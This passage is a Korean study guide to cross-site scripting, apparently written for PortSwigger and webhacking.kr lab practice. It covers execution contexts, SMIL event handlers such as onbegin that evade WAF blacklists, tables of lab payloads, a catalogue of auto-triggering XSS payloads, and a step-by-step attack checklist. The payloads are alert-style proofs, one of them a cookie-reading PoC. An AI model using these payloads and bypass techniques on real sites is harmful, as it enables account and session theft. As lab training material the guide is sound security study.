    <!-- 이 rect 안에 animate 넣으면 이 rect의 속성을 애니메이션 -->
    <animateTransform 
      attributeName="transform"    
      <!-- └── 뭘 애니메이션할지 (transform 속성) -->
      type="rotate"                 
      <!-- └── 어떤 종류의 transform (회전) -->
      from="0" to="360"             
      <!-- └── 시작값 → 끝값 (0도에서 360도로) -->
      dur="2s"                       
      <!-- └── 2초 동안 -->
      repeatCount="indefinite"      
      <!-- └── 무한 반복 -->
    />
  </rect>
</svg>
<!-- 결과: 빨간 사각형이 계속 회전 -->
```

**애니메이션 요소 종류:**

| 요소 | 뭘 함 | 예시 |
|------|-------|------|
| `<animate>` | 아무 속성이나 애니메이션 | 색상, 크기 변경 등 |
| `<animateTransform>` | transform 속성 (회전/이동/크기) | 회전, 이동 |
| `<animateMotion>` | 경로 따라 이동 | 곡선 경로 움직임 |
| `<set>` | 특정 시점에 속성값 설정 | 애니메이션 아닌 즉시 변경 |

**비유:** SMIL은 "**애니메이션 레시피**". 시간 흐름에 따라 뭐가 어떻게 바뀌는지 적어둔 지시서.

**언제 등장?** SVG 애니메이션 요소가 통과하는 랩. SMIL 이벤트는 블랙리스트에서 자주 누락됨.

---

### 22. SMIL 이벤트 (onbegin, onend, onrepeat) ★★

> **한 줄:** SMIL 애니메이션 요소에만 있는 **특수 이벤트 핸들러 속성**.
> **WAF 블랙리스트에서 자주 누락됨** → XSS 우회 벡터.

```html
<svg>
  <animateTransform 
    onbegin="alert(1)"             
    <!-- └── 애니메이션 시작 시 발동 (SMIL 전용 이벤트 핸들러)
         └── 핸들러 안의 JS가 실행됨 -->
    attributeName="transform"      
    <!-- └── 애니메이션 대상 속성 (필수. 없으면 애니메이션 자체가 "시작" 안 함) -->
    dur="1s"                       
    <!-- └── 지속 시간 (있어야 "유효한 애니메이션"으로 인식) -->
  />
</svg>

<!-- 단계별 작동:
     1) 브라우저가 svg를 파싱 → SVG 컨테이너 생성
     2) animateTransform을 파싱 → 애니메이션 요소 생성
     3) attributeName과 dur이 있어서 애니메이션이 "유효"
     4) 애니메이션 시작 시도 → begin 이벤트 발생
     5) onbegin에 등록된 alert(1) 실행 💥
     
     ★ 자동 트리거: SVG 파싱 즉시. 사용자 조작 불필요. -->
```

**SMIL 이벤트 3종:**
| 이벤트 | 발동 시점 |
|--------|----------|
| `onbegin` | 애니메이션이 **시작**되는 순간 |
| `onend` | 애니메이션이 **끝나는** 순간 (dur 끝남) |
| `onrepeat` | 애니메이션이 **반복**되는 순간 (repeatCount 있을 때) |

**왜 공격에서 중요:**
- WAF 블랙리스트는 보통 **HTML 표준 이벤트에 집중** (onclick, onerror, onload 등)
- SMIL 이벤트는 SVG 애니메이션 요소에만 있어서 **잘 알려지지 않음**
- 블랙리스트 wordlist에 **잘 안 들어감** → 뚫림

**비유:** 일반 자물쇠 세트(HTML 이벤트)엔 다 있는데, **SVG 애니메이션 전용 자물쇠(SMIL)는 열쇠 재고가 없음**. 그래서 못 막음.

**언제 등장?** SVG 허용 랩. HTML 이벤트가 전부 차단일 때 마지막 희망.

---

# Part 2. HTML 구성 체계 — 큰 그림

```
HTML 문서
│
├─ 태그(tag)              ← <div>, <img>, <svg>, <script> 같은 것
│   │
│   ├─ 속성(attribute)    ← 태그 안의 "이름=값" 쌍
│   │   │
│   │   ├─ 일반 속성       ← id, class, width, height, style ...
│   │   ├─ URL 속성        ← href, src, action
│   │   └─ 이벤트 핸들러   ← onclick, onerror, onload, onbegin ...
│   │                        (★ "on"으로 시작하는 특수 속성)
│   │
│   └─ 콘텐츠(content)    ← 태그 안의 글자/다른 태그
│
└─ 특수 문맥
    ├─ <script> 안         ← JS 코드가 바로 실행됨
    └─ JS 함수 인자 자리   ← eval("..."), setTimeout("...") 등
```

**한 문장으로:** HTML은 **태그**로 만들어지고, 태그는 **속성과 콘텐츠**를 가져. 속성 중 일부(**이벤트 핸들러**)만이 JS를 실행함.

---

# Part 3. 태그 분류

| 태그 종류 | 예시 | 특징 | JS 실행? |
|-----------|------|------|---|
| **일반 콘텐츠 태그** | `<div>`, `<p>`, `<span>` | 그냥 구조 표시 | ❌ |
| **미디어 태그** | `<img>`, `<video>`, `<svg>`, `<image>` | 리소스 로드/표시 | 이벤트 핸들러로만 ⭕ |
| **네비게이션 태그** | `<a>`, `<iframe>`, `<form>` | URL로 이동 가능 | `javascript:` 또는 이벤트 ⭕ |
| **스크립트 태그** | `<script>` | ★ 안의 내용이 JS로 바로 실행 | ⭕ (자동) |
| **SVG 그리기 태그** | `<circle>`, `<rect>`, `<text>`, `<line>` | 그림만 그림 | ❌ |
| **SVG 애니메이션 태그** | `<animate>`, `<animateTransform>`, `<set>` | 애니메이션 요소 | SMIL 이벤트로 ⭕ |
| **폼 태그** | `<input>`, `<button>`, `<textarea>` | 사용자 입력 받기 | 이벤트 핸들러로 ⭕ |

---

# Part 4. 속성 분류 — ★ 가장 중요

```
속성(attribute)
│
├─ 일반 속성  (★ JS 실행 못 함)
│   ├─ id="a"           ← 이름표. URL #a가 찾아올 식별자.
│   ├─ class="btn"      ← 스타일링용 클래스.
│   ├─ style="..."      ← CSS. 요즘 브라우저에선 CSS로 JS 못 실행.
│   ├─ tabindex="1"     ← 포커스 가능하게 만듦. 커스텀 태그 공격에 필수.
│   ├─ autofocus        ← 페이지 로드 시 자동 포커스 (폼 요소에서만 자동, 커스텀엔 안 먹힘)
│   ├─ width, height    ← 크기
│   ├─ alt, title       ← 설명/툴팁
│   └─ attributename, dur, from, to, values, begin   ← SMIL 애니메이션 속성
│
├─ URL 속성 (값이 "주소"로 해석됨)
│   ├─ href              ← <a>, <link>
│   ├─ src               ← <iframe>, <img>, <script>
│   ├─ action            ← <form>
│   ├─ formaction        ← <input type=submit>
│   ├─ data              ← <object>
│   └─ xlink:href        ← <svg> 안의 요소
│
│   ★ 이 자리에 "javascript:alert(1)" 넣을 수 있음
│   ★ 단, 네비게이션 태그 자리여야 "실행"됨 (리소스 로드 자리는 X)
│
└─ 이벤트 핸들러 속성 (★ JS 실행 자리)
    │
    ├─ HTML 표준 (on + 이벤트명)
    │   ├─ 사용자 조작 이벤트
    │   │   ├─ onclick       ← 클릭 시
    │   │   ├─ onmouseover   ← 마우스 올림
    │   │   ├─ onfocus       ← 포커스 받을 때
    │   │   ├─ onblur        ← 포커스 잃을 때
    │   │   └─ onsubmit      ← 폼 제출
    │   │
    │   └─ 자동 발생 이벤트  (★ 공격에서 선호됨)
    │       ├─ onload        ← 로드 완료 시
    │       ├─ onerror       ← 에러 시 (이미지 로드 실패 등)
    │       ├─ onresize      ← 크기 바뀔 때
    │       ├─ onhashchange  ← URL 해시 변경
    │       └─ onanimationstart ← CSS 애니메이션 시작
    │
    └─ SMIL (SVG 애니메이션 전용)  ★ 블랙리스트에서 자주 누락됨
        ├─ onbegin       ← 애니메이션 시작 시 (자동)
        ├─ onend         ← 애니메이션 끝날 때
        └─ onrepeat      ← 애니메이션 반복 시
```

---

# Part 5. JS가 실행되는 "4자리" ★★

**이 4곳이 전부야. 다른 자리에 JS처럼 생긴 글자를 넣어도 그냥 "글자"일 뿐.**

```
┌─────────────────────────────────────────────────┐
│  ① <script> 태그 안                              │
│     <script>alert(1)</script>                   │
│     → 바로 실행됨                                │
│     (WAF가 보통 가장 먼저 차단하는 벡터)         │
└─────────────────────────────────────────────────┘

┌─────────────────────────────────────────────────┐
│  ② 이벤트 핸들러 속성 안                         │
│     <img onerror="alert(1)">                    │
│         └──┬──┘  └──┬──┘                        │
│         실행 자리  실행할 JS                     │
│     → 그 이벤트 발생 시 실행                    │
│     (XSS의 주력 공격 벡터)                       │
└─────────────────────────────────────────────────┘

┌─────────────────────────────────────────────────┐
│  ③ javascript: 스킴 URL (네비게이션 자리)        │
│     <a href="javascript:alert(1)">              │
│        └┬─┘ └─────┬─────┘                       │
│       URL자리  "javascript:" 뒤는 JS            │
│     → 클릭/이동 시 실행                          │
│     ★ 주의: 네비게이션 태그여야 함               │
│       (img, image, link는 안 됨)                 │
└─────────────────────────────────────────────────┘

┌─────────────────────────────────────────────────┐
│  ④ JS 함수의 인자 (이미 JS 실행 중일 때)         │
│     eval("alert(1)")                            │
│     setTimeout("alert(1)", 100)                 │
│     new Function("alert(1)")()                  │
│     → 그 함수가 실행하면 돌아감                  │
│     (DOM XSS의 전형)                             │
└─────────────────────────────────────────────────┘
```

**공격 설계 시 질문 순서:**
1. 내 입력이 어느 **문맥**에 꽂히나? (Part 1-8 — 문맥)
2. 그 문맥에서 **어느 자리**로 입력을 밀어넣을 수 있나? (①~④)
3. 그 자리를 **어떻게 트리거**할까? (자동 vs 사용자 조작)

---

# Part 6. 지금까지 푼 랩 해석표

## 6-1. PortSwigger XSS 트랙 — DOM XSS 기초 4개

소스(source) → 싱크(sink) 관점으로 해석.

| 랩 | 싱크 | Payload | 어느 자리? | 트리거 | 핵심 트릭 |
|----|------|---------|------------|--------|-----------|
| DOM XSS via `document.write` | `document.write` | `"><img src=x onerror=alert(1)>` | **② onerror 이벤트 핸들러** | 이미지 로드 실패 | 기존 `img src` 속성 **탈출**(`">`) 후 새 img 삽입 |
| DOM XSS via `innerHTML` | `innerHTML` (div에 통째 삽입) | `<img src=x onerror=alert(1)>` | **② onerror 이벤트 핸들러** | 이미지 로드 실패 | 탈출 불필요. `<script>`는 안 되고 `<img onerror>`로 우회 |
| DOM XSS in jQuery `href` attribute sink | `$('#backLink').attr('href', returnPath)` | `javascript:alert(document.cookie)` | **③ javascript: URL** | **사용자가 back 링크 클릭** | returnPath URL 파라미터로 주입. 쿠키 탈취 PoC |
| DOM XSS in jQuery selector sink with hashchange event | `location.hash` → 셀렉터 | `<iframe src="랩/#" onload="this.src+='#새해시'">` 안에 `<img src=x onerror=print()>` | **② onerror 이벤트 핸들러** | `hashchange` 이벤트로 자동 발동 | exploit server에서 iframe hash 변경 → 피해자 브라우저에서 `print()` |

## 6-2. PortSwigger XSS 트랙 — WAF 우회 / Context 중심

| 랩 | Payload | 어느 자리? | 트리거 방식 | 핵심 포인트 |
|----|---------|-----------|------------|-------------|
| Reflected DOM XSS (eval sink) | `\"};alert(1)//` | **④ eval 함수 인자** | 서버가 eval에 집어넣음 | 백슬래시 역이용(`\\`)으로 서버 이스케이프 우회 → 문자열+객체 탈출. 방어: `JSON.parse` 사용 |
| Stored DOM XSS (blog comment) | `<><img src=x onerror=alert(1)>` | **② onerror 이벤트 핸들러** | 이미지 로드 실패 | `escapeHTML`의 `.replace('<','&lt;')`가 `/g` 없어서 첫 꺾쇠만 치환 → 미끼 `<>`로 소진. 방어: `/g` 전역 치환 또는 `textContent` |
| Reflected XSS with most tags and attributes blocked | `<body onresize=print()>` + iframe | **② onresize 이벤트 핸들러** | iframe 폭 변경 → body 리사이즈 | 블랙리스트 WAF 통과 이벤트 13개 중 유일한 **자동 트리거 가능** 이벤트. iframe으로 외부에서 리사이즈 유도 |
| Reflected XSS with all tags blocked except custom ones | `<xyz onfocus=alert(document.cookie) tabindex=1>` + URL `#a` + `window.location` | **② onfocus 이벤트 핸들러** | URL fragment `#a`로 자동 포커스 | `X-Frame-Options: SAMEORIGIN`으로 iframe 차단 → `<script>window.location=...</script>`로 navigation 우회 |
| Reflected XSS with some SVG markup allowed (진행 중) | 예상: `<svg><animatetransform onbegin=alert(1) attributename=transform dur=1s />` | **② SMIL 이벤트 핸들러 (onbegin)** | 애니메이션 자동 시작 | 블랙리스트가 HTML 표준 이벤트만 커버 → SMIL 전용 이벤트 누락 노림 |

## 6-3. webhacking.kr (보조 참고)

XSS는 아니지만 공격 사고의 기초가 되는 문제들:

| 문제 | 유형 | 핵심 기법 |
|------|------|----------|
| code-3 | JS 난독화 분석 | AAEncode 디코딩, 문자 비교 후 리다이렉트 로직 추적 |
| js-6 / old-19 | 클라이언트 측 로직 우회 | 쿠키값 MD5 해싱 + Base64 인코딩 구조 분석, `admin` 필터를 `admi`+`n` 분할로 우회 |
| web-10, js-4, web-18 | 진행 중 | — |

## 6-4. 공통 패턴 요약

**XSS 공격의 공통점:**
- **①~④ 중 어느 자리에 꽂느냐**가 거의 전부
- **②(이벤트 핸들러)가 가장 자주 쓰이는 자리** — 지금까지 푼 XSS 랩 10개 중 8개가 ② 사용
- **자동 트리거 이벤트**(onerror, onresize, onfocus+#a, onbegin, hashchange, onload) 선택이 관건
- WAF 블랙리스트 우회 → **잘 알려지지 않은 이벤트/태그/문법** 찾기
- 전달 메커니즘 차단(X-Frame-Options 등) → **다른 전달 수단**(navigation) 모색

**공격 벡터 선택 기준:**
- 저장 됨 → Stored (피해자가 평범히 방문)
- 반사만 됨 → Reflected (악성 URL로 유도)
- 서버는 안전한 데이터만 줌 → DOM-based (클라이언트 JS 싱크 공격)

---

# Part 7. 흔한 실수 분석 — "왜 안 되는지"

### 실수 1: 아무 속성에나 alert 넣기

```html
<text="alert(1)" />
```

**분석:**
```
문법 분해:
├─ "<text=..." : 이게 "text"라는 태그 이름 뒤에 "=..."가 붙은 모양
├─ 사실상 문법 깨짐 (텍스트에 attributes 이름이 없이 "=값"만 있는 꼴)
└─ 설령 문법이 맞아도:

4자리 지도 대입:
├─ ① script? ❌ (스크립트 태그 아님)
├─ ② 이벤트 핸들러? ❌ ("text"는 on으로 시작 안 함. 이벤트 핸들러 아님)
├─ ③ javascript: URL? ❌ (URL 속성 아님)
└─ ④ eval/setTimeout 인자? ❌

→ 어디에도 해당 안 됨 → 실행 불가능
```

**교훈:** 알파벳만 비슷하게 생겼다고 되는 게 아님. **"on"으로 시작하는 속성 이름**이어야 이벤트 핸들러.

---

### 실수 2: `<image>`나 `<img>`의 href/src에 javascript:

```html
<image href="javascript:alert(1)">
<img src="javascript:alert(1)">
```

**분석:**
```
javascript: 스킴이 들어가긴 함. 하지만...

태그 종류 확인:
├─ <image>는 SVG의 이미지 태그 → 이미지 로드 자리
└─ <img>는 HTML의 이미지 태그 → 이미지 로드 자리

둘 다 "이미지 파일을 가져오는 자리"지 "네비게이션 자리"가 아님.
→ javascript: URL을 "데이터로 가져오려 함" → 실패
→ 실행 안 함
```

**교훈:** javascript: 스킴은 **네비게이션 태그 자리**에만 먹힘. `<a href>`, `<iframe src>`, `<form action>`.

---

### 실수 3: `<script>`를 innerHTML에 넣기

```javascript
element.innerHTML = "<script>alert(1)</script>";
```

**분석:**
```
파싱은 됨 → DOM에 <script> 요소가 생김.
하지만 실행 안 됨.

이유: 브라우저의 보안 규칙
  "innerHTML로 삽입된 <script>는 실행하지 않는다"
  (이게 없으면 모든 innerHTML XSS가 너무 쉽게 터져서 방어 차원으로 생긴 규칙)

대안: 이벤트 핸들러로 실행
  element.innerHTML = "<img src=x onerror=alert(1)>";
  → 이건 실행됨. 왜냐하면 "이미지 로드 실패"는 innerHTML 삽입 후 자연히 일어나는 사건.
```

**교훈:** innerHTML에선 `<script>` 못 쓰고 **이벤트 핸들러 기반**(`<img onerror>`, `<svg onload>`)으로 우회.

---

### 실수 4: `#a`를 검색창에 함께 입력

```
검색어: <xyz id=a onfocus=alert(1) tabindex=1>#a
```

**분석:**
```
사용자 입력: 위 문자열 그대로
폼 제출: 브라우저가 입력을 URL 인코딩

인코딩 결과:
  ?search=%3Cxyz%20id%3Da%20onfocus%3Dalert(1)%20tabindex%3D1%3E%23a
                                                                └─┬─┘
                                                              #가 %23으로 인코딩됨
                                                              → URL fragment 아니라 그냥 글자

결과: 
  - 브라우저가 "URL 끝 #a"로 인식 못 함
  - 자동 포커스 발동 안 됨
  - 공격 실패
```

**교훈:** `#a`는 **주소창에 직접 쓰거나 iframe src의 URL 끝에** 붙여야 fragment로 유지됨.

---

### 실수 5: WAF 통과 = 공격 성공으로 착각

```html
<xyz onabort=alert(1)>  <!-- WAF 통과 (onabort 블랙리스트에 없음) -->
```

**분석:**
```
WAF 통과 성공 ✅
하지만 실행 안 됨 ❌

이유: 트리거 조건이 안 맞음
  - onabort는 "로드 중단" 이벤트
  - 트리거 조건: 리소스 로딩이 중간에 취소됨
  - 평범한 페이지 방문 → 로드 완료 → 중단 안 됨 → onabort 안 터짐

핵심: WAF 통과 ≠ 트리거 가능
```

**교훈:** 통과한 이벤트 중 **자동으로 발생시킬 수 있는 조건**이 있는지 확인. "통과했다고 끝이 아님".

---

### 실수 6: iframe이 안 되면 다른 태그로 찾기

**상황:** exploit server의 iframe이 랩 서버의 X-Frame-Options로 차단당함.

**잘못된 사고:** "그럼 iframe 말고 다른 임베드 태그 찾자. object? embed?"

**올바른 사고:** 
```
iframe = "임베드" 방식
X-Frame-Options = "임베드 방어"

→ 임베드 방어를 우회하려 하지 말고, 아예 임베드가 아닌 방식(=네비게이션)으로 전환.

해답: <script>window.location="..."</script>
     → 임베드가 아니라 피해자 브라우저를 그 URL로 "이동"시킴
     → X-Frame-Options는 네비게이션 못 막음
```

**교훈:** **공격 메커니즘 레벨**에서 다시 생각. 방어의 작동 범위 밖으로 벗어나기.

---

# Part 8. 자주 쓰는 공격 payload 패턴

### ① script 태그 (WAF 없을 때 가장 쉬운 벡터)
```html
<script>alert(1)</script>
```

### ② 이벤트 핸들러 — 자동 트리거
```html
<!-- 이미지 로드 실패 -->
<img src=x onerror=alert(1)>

<!-- SVG 로드 완료 -->
<svg onload=alert(1)>

<!-- 바디 로드 완료 -->
<body onload=alert(1)>

<!-- iframe 로드 실패 -->
<iframe src=x onerror=alert(1)>

<!-- 자동 포커스 (폼 요소에서) -->
<input autofocus onfocus=alert(1)>

<!-- 자동 포커스 (커스텀 태그 + URL fragment) -->
<xyz id=a onfocus=alert(1) tabindex=1>
<!-- URL 끝에 #a 붙임 -->

<!-- SMIL 애니메이션 시작 -->
<svg><animate onbegin=alert(1) attributename=x dur=1s />
<svg><animateTransform onbegin=alert(1) attributename=transform dur=1s />
```

### ② 이벤트 핸들러 — 사용자 트리거
```html
<a href=# onclick=alert(1)>click</a>
<button onclick=alert(1)>click</button>
<input onmouseover=alert(1) value="호버하세요">
```

### ③ javascript: URL
```html
<a href=javascript:alert(1)>click</a>
<iframe src=javascript:alert(1)>
<form action=javascript:alert(1)><input type=submit>
```

### ④ DOM XSS 패턴 (문자열 탈출)
```javascript
// eval sink - JS 문자열 문맥
';alert(1);//
";alert(1);//

// eval sink - 백슬래시 이스케이프 우회
\";alert(1);//
\"};alert(1);//

// innerHTML sink
<img src=x onerror=alert(1)>

// document.write sink
<script>alert(1)</script>
또는 "><svg onload=alert(1)>  (속성 안에 꽂힐 때)
```

### 자동 트리거 조합 모음

**URL fragment + onfocus 자동 발동:**
```html
<xyz id=a onfocus=alert(1) tabindex=1>
<!-- URL: ?search=...#a -->
```

**iframe + onresize 자동 발동:**
```html
<!-- exploit server 쪽 -->
<iframe src="피해자URL" onload="this.style.width='100px'"></iframe>
<!-- 피해자URL 쪽 -->
<body onresize=alert(1)>
```

**exploit server 자동 이동 (X-Frame-Options 우회):**
```html
<script>window.location="악성URL"</script>
```

**hashchange 이벤트 발동 (iframe 안에서):**
```html
<!-- exploit server 쪽 -->
<iframe src="피해자URL#" onload="this.src+='#새해시'"></iframe>
<!-- 피해자URL#새해시가 됨 → hashchange 발동 -->
```

---

# Part 9. 공격 설계 체크리스트

새 랩 받으면 이 순서대로.

```
[STEP 1] 문맥 분석
├─ 랩 검색창에 평범한 식별자(TESTMARKER12345) 넣기
├─ 응답을 Ctrl+U(페이지 소스)로 열기 (F12 Elements는 거짓말함)
├─ Ctrl+F로 식별자 찾기
└─ 어느 문맥인지 분류:
   □ HTML 텍스트 (가장 쉬움)
   □ 속성 값 (탈출 필요: ">)
   □ JS 문자열 (탈출 필요: ';)
   □ URL 속성 (javascript: 가능)
   □ 기타 (별도 분석)

[STEP 2] WAF 탐색
├─ 기본 테스트: <script>alert(1)</script> → 차단 메시지 뭐야?
├─ 태그 전수조사 (fetch 코드)
├─ 속성 전수조사
├─ 이벤트 핸들러 전수조사 (HTML 표준 + SMIL)
└─ 어떤 조합이 통과하는지 기록

[STEP 3] 실행 자리 선택
├─ ① <script> 통과함? → 쓰기
├─ ② 통과한 이벤트 핸들러 있음? → 자동 트리거 가능한 것 고르기
├─ ③ 네비게이션 태그 통과? → javascript: URL
└─ ④ eval/setTimeout 싱크 있음? → 문자열 탈출

[STEP 4] 트리거 설계
├─ 자동 트리거면: 수동 URL로 검증
├─ 사용자 조작 필요: 피해자 유도 설계 (exploit server 활용)
└─ 자동 안 되고 사용자 조작도 설계 못 함: STEP 3로 돌아가서 다른 자리 모색

[STEP 5] 전달 메커니즘 (Reflected의 경우)
├─ 수동 URL로 공격 성립 확인
├─ exploit server의 Body에 어떻게 담을지:
│  ├─ iframe (X-Frame-Options 체크)
│  └─ <script>window.location="..."</script> (iframe 대안)
└─ Deliver to victim

[STEP 6] 콘솔 확인 (안 터질 때)
├─ F12 Console 열기
├─ 빨간 에러 메시지 확인:
│  ├─ "Refused to display... X-Frame-Options" → navigation으로 전환
│  ├─ "Refused to execute inline script... CSP" → CSP 우회 필요
│  └─ 기타 보안 에러
└─ 에러가 돌파구를 알려줌
```

---

**모르는 용어가 나오면 Part 1로 돌아가서 번호 짚어봐. 랩 하나 풀 때마다 여기 돌아와서 "어느 자리를 썼나" 분류하는 습관을 들이면 패턴이 몸에 익어.**

**이 설명서는 대화 중 새 개념이 나올 때마다 추가/보강됨.** 빈 자리 보이거나 더 상세히 알고 싶은 부분 있으면 말해.
